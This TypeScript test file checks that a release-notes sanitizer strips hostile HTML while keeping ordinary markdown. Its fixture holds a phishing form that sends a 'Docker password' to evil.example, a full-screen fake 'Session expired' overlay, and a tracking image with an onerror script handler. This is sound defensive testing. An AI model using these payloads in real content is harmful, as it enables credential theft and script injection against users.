import { describe, expect, it } from "vite-plus/test";
import { renderReleaseNotes } from "../features/updates/releaseNotes";

// Release notes come from the update manifest and are not covered by the
// installer signature, so this payload is the attacker-controlled case: a
// password form styled to look like an app prompt, followed by ordinary
// markdown the dialog still has to render.
const notes = [
  "## Highlights",
  "",
  "- Faster startup",
  "- **Bold** and *italic* notes",
  "",
  '<form action="https://evil.example/steal" method="get">',
  '<label>Docker password <input name="password" type="password"></label>',
  '<button type="submit">Continue</button></form>',
  "",
  "<style>.appdialog{display:none}</style>",
  "",
  '<p style="position:fixed;inset:0;background:#fff">Session expired</p>',
  "",
  '<img src="https://evil.example/track.png" alt="tracker" onerror="alert(1)">',
  "",
  "| Platform | Status |",
  "| --- | --- |",
  "| Linux | Ready |",
  "",
  "```sh",
  "sbx version",
  "```",
  "",
  "[release notes](https://example.com/releases)",
].join("\n");

const render = (html: string) => new DOMParser().parseFromString(html, "text/html").body;

describe("release notes sanitizer", () => {
  it("drops forms, form controls, styles and embedded content", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("form")).toBeNull();
    expect(body.querySelector("input")).toBeNull();
    expect(body.querySelector("button")).toBeNull();
    expect(body.querySelector("style")).toBeNull();
    expect(body.querySelector("img")).toBeNull();
    expect(body.querySelector("[style]")).toBeNull();
    expect(body.querySelector("[action]")).toBeNull();
    expect(body.querySelector("[onerror]")).toBeNull();
  });

  it("keeps the markdown the dialog renders", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("h2")?.textContent).toBe("Highlights");
    expect(body.querySelectorAll("ul li")).toHaveLength(2);
    expect(body.querySelector("strong")?.textContent).toBe("Bold");
    expect(body.querySelector("em")?.textContent).toBe("italic");
    expect(body.querySelector("table th")?.textContent).toBe("Platform");
    expect(body.querySelector("pre code")?.textContent).toContain("sbx version");
  });

  it("keeps link text without leaving an actionable anchor", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("a")).toBeNull();
    expect(body.querySelector("[href]")).toBeNull();
    expect(body.textContent).toContain("release notes");
  });
});
